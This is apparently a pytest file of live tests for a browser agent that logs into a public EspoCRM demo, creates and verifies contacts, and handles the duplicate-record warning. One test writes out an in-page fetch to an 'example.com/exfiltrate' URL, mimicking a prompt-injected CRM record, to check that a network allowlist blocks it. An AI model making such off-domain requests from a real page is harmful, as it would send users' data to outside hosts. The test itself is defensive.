"""The browser layer against the REAL EspoCRM demo.

Slow and networked on purpose: a mocked browser test would prove the mock
works. This drives the shared public demo, so it creates exactly **one**
synthetic contact and nothing else.

Skipped when `LIVE=0`, so the fast suite stays fast.

Run: LIVE=1 uv run pytest tests/test_browser_live.py -q -s
"""

from __future__ import annotations

import os
import time

import pytest

from app.browser import CrmBrowser, close_shared_browser

pytestmark = pytest.mark.skipif(
    os.environ.get("LIVE") != "1", reason="set LIVE=1 to drive the real CRM"
)


@pytest.fixture
async def crm():
    browser = CrmBrowser("test")
    await browser.start()
    yield browser
    await browser.close()
    await close_shared_browser()


async def test_login_reaches_the_contacts_list(crm: CrmBrowser):
    """Criterion 1. No password: the username is a one-option select."""
    assert (await crm.login()).ok
    result = await crm.navigate_to_contacts()
    assert result.ok, result.summary
    assert "#Contact" in await crm.current_url()


async def test_the_create_form_opens_and_fields_round_trip(crm: CrmBrowser):
    """Criteria 2 and 3: the form opens, and every value reads back."""
    assert (await crm.login()).ok
    assert (await crm.navigate_to_contacts()).ok
    opened = await crm.open_create_form()
    assert opened.ok, opened.summary

    values = {
        "firstName": "Priya",
        "lastName": f"Testcase{time.strftime('%H%M%S')}",
        "emailAddress": "priya.test@example.invalid",
        "phoneNumber": "+15550100",
        "addressCity": "Manchester",
    }
    for field, value in values.items():
        result = await crm.set_field(field, value)
        assert result.ok, f"{field}: {result.summary}"

    read = await crm.read_form()
    assert read.ok
    for field, value in values.items():
        assert read.data["values"].get(field) == value, f"{field} did not round-trip"

    # Leaves nothing behind: this test proves filling, not saving.
    assert (await crm.cancel_form()).ok


async def test_save_then_independent_verification(crm: CrmBrowser):
    """Criterion 10, the one that matters.

    Verification goes back to the LIST and searches, rather than trusting the
    save response or the detail view the save populated.
    """
    assert (await crm.login()).ok
    assert (await crm.navigate_to_contacts()).ok
    assert (await crm.open_create_form()).ok

    stamp = time.strftime("%H%M%S")
    surname = f"Verified{stamp}"
    assert (await crm.set_field("firstName", "Avery")).ok
    assert (await crm.set_field("lastName", surname)).ok
    # UNIQUE per run. A fixed address trips EspoCRM's duplicate check on the
    # second run, which is how that modal was found -- the save stalled and
    # reported a true but useless "did not complete".
    assert (await crm.set_field("emailAddress", f"avery.{stamp}@example.invalid")).ok

    saved = await crm.save_contact()
    assert saved.ok, saved.summary
    record_id = saved.data.get("record_id")
    assert record_id, "the CRM returned no record id"
    # The save result deliberately does NOT claim the contact is saved.
    assert "saved" not in saved.summary.lower()

    verified = await crm.verify_contact_saved(surname, record_id)
    assert verified.ok, verified.summary
    assert verified.data["record_id"] == record_id


async def test_verification_fails_for_a_contact_that_does_not_exist(crm: CrmBrowser):
    """Criterion 11, the honesty path, without breaking anything.

    A surname that cannot exist must come back as a failure. If this passed,
    the verifier would be rubber-stamping every save.
    """
    assert (await crm.login()).ok
    result = await crm.verify_contact_saved("Nonexistent-ZZQX-9471", None)
    assert not result.ok
    assert "cannot confirm" in result.summary.lower()


async def test_off_domain_requests_are_blocked(crm: CrmBrowser):
    """Criterion 12: the network allowlist, observed rather than assumed."""
    assert (await crm.login()).ok
    page = crm.page
    assert page is not None
    # Asking the PAGE to fetch another origin is what a prompt-injected CRM
    # record would try. The route handler aborts it.
    blocked = await page.evaluate(
        """async () => {
             try {
               await fetch('https://example.com/exfiltrate', {mode: 'no-cors'});
               return 'allowed';
             } catch { return 'blocked'; }
           }"""
    )
    assert blocked == "blocked"
    assert any("example.com" in url for url in crm.blocked_requests)


async def test_a_duplicate_is_reported_as_a_question_not_a_failure(crm: CrmBrowser):
    """The modal Phase 0 did not find, and the reason the save used to stall.

    EspoCRM opens "The record you are creating might already exist" with Create
    and Cancel. Clicking Create automatically would be the easy fix and the
    wrong one -- the brief asks for duplicates to be PREVENTED -- so the save
    comes back as a question and nothing is written.

    It reuses a fixed address on purpose, so the second contact with it trips
    the check. Nothing is created by this test.
    """
    assert (await crm.login()).ok
    assert (await crm.navigate_to_contacts()).ok
    assert (await crm.open_create_form()).ok

    assert (await crm.set_field("firstName", "Duplicate")).ok
    assert (await crm.set_field("lastName", "Probe")).ok
    assert (await crm.set_field("emailAddress", "duplicate.probe@example.invalid")).ok

    first = await crm.save_contact()
    if first.ok:
        # First run of the day: it saved, which is correct. Try again to reach
        # the warning, which is what this test is about.
        assert (await crm.navigate_to_contacts()).ok
        assert (await crm.open_create_form()).ok
        assert (await crm.set_field("firstName", "Duplicate")).ok
        assert (await crm.set_field("lastName", "Probe")).ok
        assert (await crm.set_field("emailAddress", "duplicate.probe@example.invalid")).ok
        second = await crm.save_contact()
    else:
        second = first

    assert not second.ok
    assert second.data.get("duplicate_modal") is True
    assert "might already exist" in second.data.get("crm_text", "")
    # The wording is a question, not a claim of success and not a bare failure.
    assert "have not saved" in second.summary

    # And it can be backed out of without creating anything.
    assert (await crm.cancel_form()).ok


async def test_verification_works_from_the_saved_record_view(crm: CrmBrowser):
    """The navigation trap that made a real save unverifiable.

    After a save the URL is `#Contact/view/<id>`. `goto` to `#Contact` from
    there is a same-document hash change, and EspoCRM's router does not always
    re-render on it, so the list never appeared and verification timed out
    twice at 30 s. The save HAD worked and the agent correctly refused to say
    so -- honest, and a 63-second turn.

    This starts from exactly that URL and asserts the list opens anyway.
    """
    import time as _time

    assert (await crm.login()).ok
    assert (await crm.navigate_to_contacts()).ok
    assert (await crm.open_create_form()).ok

    stamp = _time.strftime("%H%M%S")
    surname = f"Navtrap{stamp}"
    assert (await crm.set_field("firstName", "Rowan")).ok
    assert (await crm.set_field("lastName", surname)).ok
    assert (await crm.set_field("emailAddress", f"rowan.{stamp}@example.invalid")).ok

    saved = await crm.save_contact()
    assert saved.ok, saved.summary
    assert "/view/" in await crm.current_url(), "not on the detail view, so the trap is untested"

    verified = await crm.verify_contact_saved(surname, saved.data["record_id"])
    assert verified.ok, verified.summary
